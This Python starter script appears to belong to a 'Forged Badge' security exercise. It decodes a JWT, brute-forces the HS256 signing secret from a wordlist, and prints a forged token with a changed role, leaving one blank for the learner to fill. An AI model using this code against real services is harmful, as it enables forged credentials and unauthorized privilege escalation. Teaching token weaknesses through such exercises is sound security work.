"""
Forged Badge starter script. Python 3 standard library only.

Usage (wordlist.txt must be in the same folder):
    python3 jwt_starter.py <your badge token>

It shows what is inside your badge, tries every word in wordlist.txt as
the signing secret, and then prints a new badge signed with that secret.
Two things to do before it works:
  1. Fill in the one blank in find_secret().
  2. Change NEW_ROLE to the role you want.
"""
import base64
import hashlib
import hmac
import json
import sys

NEW_ROLE = "visitor"  # the role written into your forged badge


def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)).decode()


def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def sign(secret, signing_input):
    """HS256: an HMAC-SHA256 of 'header.payload', keyed with the secret."""
    mac = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256)
    return b64url_encode(mac.digest())


def find_secret(signing_input, signature):
    with open("wordlist.txt", encoding="utf-8") as f:
        for line in f:
            word = line.strip()
            # Sign the badge with this word. If the result matches the real
            # signature, this word is the server's secret.
            if sign(____, signing_input) == signature:
                return word
    return None


if len(sys.argv) != 2:
    sys.exit("usage: python3 jwt_starter.py <your badge token>")

header_b64, payload_b64, signature = sys.argv[1].strip().split(".")
signing_input = header_b64 + "." + payload_b64
print("Header: ", b64url_decode(header_b64))
print("Payload:", b64url_decode(payload_b64))

secret = find_secret(signing_input, signature)
if secret is None:
    sys.exit("No word in wordlist.txt matched. Check the blank and the token.")
print("Secret: ", secret)

payload = json.loads(b64url_decode(payload_b64))
payload["role"] = NEW_ROLE
new_payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
new_signing_input = header_b64 + "." + new_payload_b64
print("New badge:")
print(new_signing_input + "." + sign(secret, new_signing_input))
